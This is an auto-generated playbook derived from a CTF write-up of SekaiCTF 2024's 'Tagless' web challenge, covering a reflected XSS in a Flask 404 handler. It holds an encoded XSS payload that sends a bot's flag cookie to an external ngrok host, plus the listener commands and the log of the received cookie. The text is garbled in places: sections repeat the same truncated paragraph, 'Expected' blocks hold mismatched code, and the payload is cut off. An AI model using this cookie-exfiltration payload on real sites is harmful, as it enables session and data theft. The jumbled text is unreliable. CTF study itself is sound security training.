# Tagless

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-53937706D1AFC74F`
> Repository: siunam321/CTF-Writeups
> Original path: SekaiCTF-2024/Web/Tagless/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/SekaiCTF-2024/Web/Tagless/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** SekaiCTF 2024
**Difficulty:** 

## Description

Solved by: @jose.fk Contributor: @siunam 160 solves / 100 points Author: @elleuch Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆

## Concept

Solved by: @jose.fk Contributor: @siunam 160 solves / 100 points Author: @elleuch Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Tagless and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- Exploitation

## Tools

python, file, docker

## Phases

### enumeration: Enumeration

Index page: In here, we can enter a message, and it'll be reflected to the white box below: There's not much we can do in here, let's read this web application's source code! In this challenge, we can download a file: First off, what's our objective in this challenge? Where's the flag? In src/bot.py, we can see that the flag is in the flag cookie: As you can see, when the visit method is called, it'll launch a headless Chrome browser, go to http://127.0.0.1:5000/, set cookie flag with the real f

```bash
┌[siunam♥Mercury]-(~/ctf/SekaiCTF-2024/Web/Tagless)-[2024.08.26|14:50:56(HKT)]
└> file dist.zip
dist.zip: Zip archive data, at least v2.0 to extract, compression method=deflate
┌[siunam♥Mercury]-(~/ctf/SekaiCTF-2024/Web/Tagless)-[2024.08.26|14:50:58(HKT)]
└> unzip dist.zip
Archive:  dist.zip
  inflating: Dockerfile
  inflating: build-docker.sh
 extracting: requirements.txt
   creating: src/
  inflating: src/app.py
  inflating: src/bot.py
   creating: src/static/
  inflating: src/static/app.js
   creating: src/templates/
  inflating: src/templates/index.html
```

**Expected:** from flask import Flask, render_template, make_response,request
from bot import *
from urllib.parse import urlparse

app = Flask(__name__, static_folder='static')
[...]
@app.route("/report", methods=["POST"])
def report():
    bot = Bot()
    url = request.form.get('url')
    if url:
        try:
            parsed_url = urlparse(url)
        except Exception:
            return {"error": "Invalid URL."}, 400
        if parsed_url.scheme not in ["http", "https"]:
            return {"error": "Invalid scheme."}, 400
        if parsed_url.hostname not in ["127.0.0.1", "localhost"]:
            return {"error": "Invalid host."}, 401
        
        bot.visit(url)
        bot.close()
        return {"visited":url}, 200
    else:
        return {"error":"URL parameter is missing!"}, 400

### enumeration: Enumeration (command 2)

Index page: In here, we can enter a message, and it'll be reflected to the white box below: There's not much we can do in here, let's read this web application's source code! In this challenge, we can download a file: First off, what's our objective in this challenge? Where's the flag? In src/bot.py, we can see that the flag is in the flag cookie: As you can see, when the visit method is called, it'll launch a headless Chrome browser, go to http://127.0.0.1:5000/, set cookie flag with the real f

```python
from selenium import webdriver
from selenium.webdriver.chrome.options import Options
import time 

class Bot:
    def __init__(self):
        chrome_options = Options()
        chrome_options.add_argument("--headless")  
        chrome_options.add_argument("--disable-gpu")
        chrome_options.add_argument("--no-sandbox") 
        chrome_options.add_argument("--disable-dev-shm-usage")
        chrome_options.add_argument("--disable-extensions") 
        chrome_options.add_argument("--window-size=1920x1080") 
        
        self.driver = webdriver.Chrome(options=chrome_options)

    def visit(self, url):
        self.driver.get("http://127.0.0.1:5000/")
        
        self.driver.add_cookie({
            "name": "flag", 
            "value": "<REDACTED_FLAG>", 
            "httponly": False  
        }) 
        
        self.driver.get(url)
        time.sleep(1)
        self.driver.refresh()
        print(f"Visited {url}")

    def close(self):
        self.driver.quit()
```

**Expected:** from flask import Flask, render_template, make_response,request
from bot import *
from urllib.parse import urlparse

app = Flask(__name__, static_folder='static')
[...]
@app.route("/report", methods=["POST"])
def report():
    bot = Bot()
    url = request.form.get('url')
    if url:
        try:
            parsed_url = urlparse(url)
        except Exception:
            return {"error": "Invalid URL."}, 400
        if parsed_url.scheme not in ["http", "https"]:
            return {"error": "Invalid scheme."}, 400
        if parsed_url.hostname not in ["127.0.0.1", "localhost"]:
            return {"error": "Invalid host."}, 401
        
        bot.visit(url)
        bot.close()
        return {"visited":url}, 200
    else:
        return {"error":"URL parameter is missing!"}, 400

### enumeration: Enumeration (command 3)

Index page: In here, we can enter a message, and it'll be reflected to the white box below: There's not much we can do in here, let's read this web application's source code! In this challenge, we can download a file: First off, what's our objective in this challenge? Where's the flag? In src/bot.py, we can see that the flag is in the flag cookie: As you can see, when the visit method is called, it'll launch a headless Chrome browser, go to http://127.0.0.1:5000/, set cookie flag with the real f

```python
@app.errorhandler(404)
def page_not_found(error):
    path = request.path
    return f"{path} not found"
```

**Expected:** from flask import Flask, render_template, make_response,request
from bot import *
from urllib.parse import urlparse

app = Flask(__name__, static_folder='static')
[...]
@app.route("/report", methods=["POST"])
def report():
    bot = Bot()
    url = request.form.get('url')
    if url:
        try:
            parsed_url = urlparse(url)
        except Exception:
            return {"error": "Invalid URL."}, 400
        if parsed_url.scheme not in ["http", "https"]:
            return {"error": "Invalid scheme."}, 400
        if parsed_url.hostname not in ["127.0.0.1", "localhost"]:
            return {"error": "Invalid host."}, 401
        
        bot.visit(url)
        bot.close()
        return {"visited":url}, 200
    else:
        return {"error":"URL parameter is missing!"}, 400

### exploitation: Exploitation

Armed with the above information, we can exfiltrate the bot's flag cookie to our attacker server. To do so, we can: Set up a simple HTTP server via Python's http.server module Set up port forwarding via Ngrok to serve our internal HTTP server to external network Send the following payload to the bot via the POST route /report URL decoded payload: HTTP server log: Nice! We got the flag! Flag: <REDACTED_FLAG>

```bash
┌[siunam♥Mercury]-(~/ctf/SekaiCTF-2024/Web/Tagless)-[2024.08.26|15:30:05(HKT)]
└> python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/SekaiCTF-2024/Web/Tagless)-[2024.08.26|15:30:04(HKT)]
└> ngrok http 80
[...]
Forwarding                    https://50e6-{Redacted}.ngrok-free.app -> http://localhost:80            
[...]
...
http://127.0.0.1:5000/%25%33%63%25%37%33%25%36%33%25%37%32%25%36%39%25%37%30%25%37%34%25%32%30%25%37%33%25%37%32%25%36%33%25%33%64%25%32%32%25%32%35%25%33%32%25%36%36%25%32%35%25%33%32%25%36%31%25%32%35%25%33%32%25%36%31%25%32%35%25%33%32%25%36%36%25%32%35%25%33%36%25%33%36%25%32%35%25%33%36%25%33%35%25%32%35%25%33%37%25%33%34%25%32%35%25%33%36%25%33%33%25%32%35%25%33%36%25%33%38%25%32%35%25%33%32%25%33%38%25%32%35%25%33%36%25%33%30%25%32%35%25%33%36%25%33%38%25%32%35%25%33%37%25%33%34%25%32%35%25%33%37%25%33%34%25%32%35%25%33%37%25%33%30%25%32%35%25%33%37%25%33%33%25%32%35%25%33%33%25%36%31%25%32%35%25%33%32%25%36%36%25%32%35%25%33%32%25%36%36%25%32%35%25%33%33%25%33%35%25%32%35%25%33%33%25%33%30%25%32%35%25%33%36%25%33%35%25%32%35%25%33%33%25%33%36%25%32%35%25%33%32%25%36%34%25%32%35%25%33%37%25%36%32%25%32%35%25%33%35%25%33%32%25%32%35%25%33%36%25%33%35%25%32%35%25%33%36%25%33%34%25%32%35%25%33%36%25%33%31%25%32%35%25%33%36%25%33%33%25%32%35%25%33%37%25%33%34%25%32%3

### exploitation: Exploitation (command 2)

Armed with the above information, we can exfiltrate the bot's flag cookie to our attacker server. To do so, we can: Set up a simple HTTP server via Python's http.server module Set up port forwarding via Ngrok to serve our internal HTTP server to external network Send the following payload to the bot via the POST route /report URL decoded payload: HTTP server log: Nice! We got the flag! Flag: <REDACTED_FLAG>

Documented artifact:

**Expected:** ┌[siunam♥Mercury]-(~/ctf/SekaiCTF-2024/Web/Tagless)-[2024.08.26|15:30:04(HKT)]
└> ngrok http 80
[...]
Forwarding                    https://50e6-{Redacted}.ngrok-free.app -> http://localhost:80            
[...]
...
http://127.0.0.1:5000/%25%33%63%25%37%33%25%36%33%25%37%32%25%36%39%25%37%30%25%37%34%25%32%30%25%37%33%25%37%32%25%36%33%25%33%64%25%32%32%25%32%35%25%33%32%25%36%36%25%32%35%25%33%32%25%36%31%25%32%35%25%33%32%25%36%31%25%32%35%25%33%32%25%36%36%25%32%35%25%33%36%25%33%36%25%32%35%25%33%36%25%33%35%25%32%35%25%33%37%25%33%34%25%32%35%25%33%36%25%33%33%25%32%35%25%33%36%25%33%38%25%32%35%25%33%32%25%33%38%25%32%35%25%33%36%25%33%30%25%32%35%25%33%36%25%33%38%25%32%35%25%33%37%25%33%34%25%32%35%25%33%37%25%33%34%25%32%35%25%33%37%25%33%30%25%32%35%25%33%37%25%33%33%25%32%35%25%33%33%25%36%31%25%32%35%25%33%32%25%36%36%25%32%35%25%33%32%25%36%36%25%32%35%25%33%33%25%33%35%25%32%35%25%33%33%25%33%30%25%32%35%25%33%36%25%33%35%25%32%35%25%33%33%25%33%36%25%32%35%25%33%32%25%36%34%25%32%35%25%33%37%25%36%32%25%32%35%25%33%35%25%33%32%25%32%35%25%33%36%25%33%35%25%32%35%25%33%36%25%33%34%25%32%35%25%33%36%25%33%31%25%32%35%25%33%36%25%33%33%25%32%35%25%33%37%25%33%34%25%32%3

### exploitation: Exploitation (command 3)

Armed with the above information, we can exfiltrate the bot's flag cookie to our attacker server. To do so, we can: Set up a simple HTTP server via Python's http.server module Set up port forwarding via Ngrok to serve our internal HTTP server to external network Send the following payload to the bot via the POST route /report URL decoded payload: HTTP server log: Nice! We got the flag! Flag: <REDACTED_FLAG>

```bash
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
127.0.0.1 - - [26/Aug/2024 15:42:05] "GET /?cookie=flag=<REDACTED_FLAG> HTTP/1.1" 200 -
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/SekaiCTF-2024/Web/Tagless)-[2024.08.26|15:30:04(HKT)]
└> ngrok http 80
[...]
Forwarding                    https://50e6-{Redacted}.ngrok-free.app -> http://localhost:80            
[...]
...
http://127.0.0.1:5000/%25%33%63%25%37%33%25%36%33%25%37%32%25%36%39%25%37%30%25%37%34%25%32%30%25%37%33%25%37%32%25%36%33%25%33%64%25%32%32%25%32%35%25%33%32%25%36%36%25%32%35%25%33%32%25%36%31%25%32%35%25%33%32%25%36%31%25%32%35%25%33%32%25%36%36%25%32%35%25%33%36%25%33%36%25%32%35%25%33%36%25%33%35%25%32%35%25%33%37%25%33%34%25%32%35%25%33%36%25%33%33%25%32%35%25%33%36%25%33%38%25%32%35%25%33%32%25%33%38%25%32%35%25%33%36%25%33%30%25%32%35%25%33%36%25%33%38%25%32%35%25%33%37%25%33%34%25%32%35%25%33%37%25%33%34%25%32%35%25%33%37%25%33%30%25%32%35%25%33%37%25%33%33%25%32%35%25%33%33%25%36%31%25%32%35%25%33%32%25%36%36%25%32%35%25%33%32%25%36%36%25%32%35%25%33%33%25%33%35%25%32%35%25%33%33%25%33%30%25%32%35%25%33%36%25%33%35%25%32%35%25%33%33%25%33%36%25%32%35%25%33%32%25%36%34%25%32%35%25%33%37%25%36%32%25%32%35%25%33%35%25%33%32%25%32%35%25%33%36%25%33%35%25%32%35%25%33%36%25%33%34%25%32%35%25%33%36%25%33%31%25%32%35%25%33%36%25%33%33%25%32%35%25%33%37%25%33%34%25%32%3

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `SekaiCTF-2024/Web/Tagless/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/SekaiCTF-2024/Web/Tagless/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
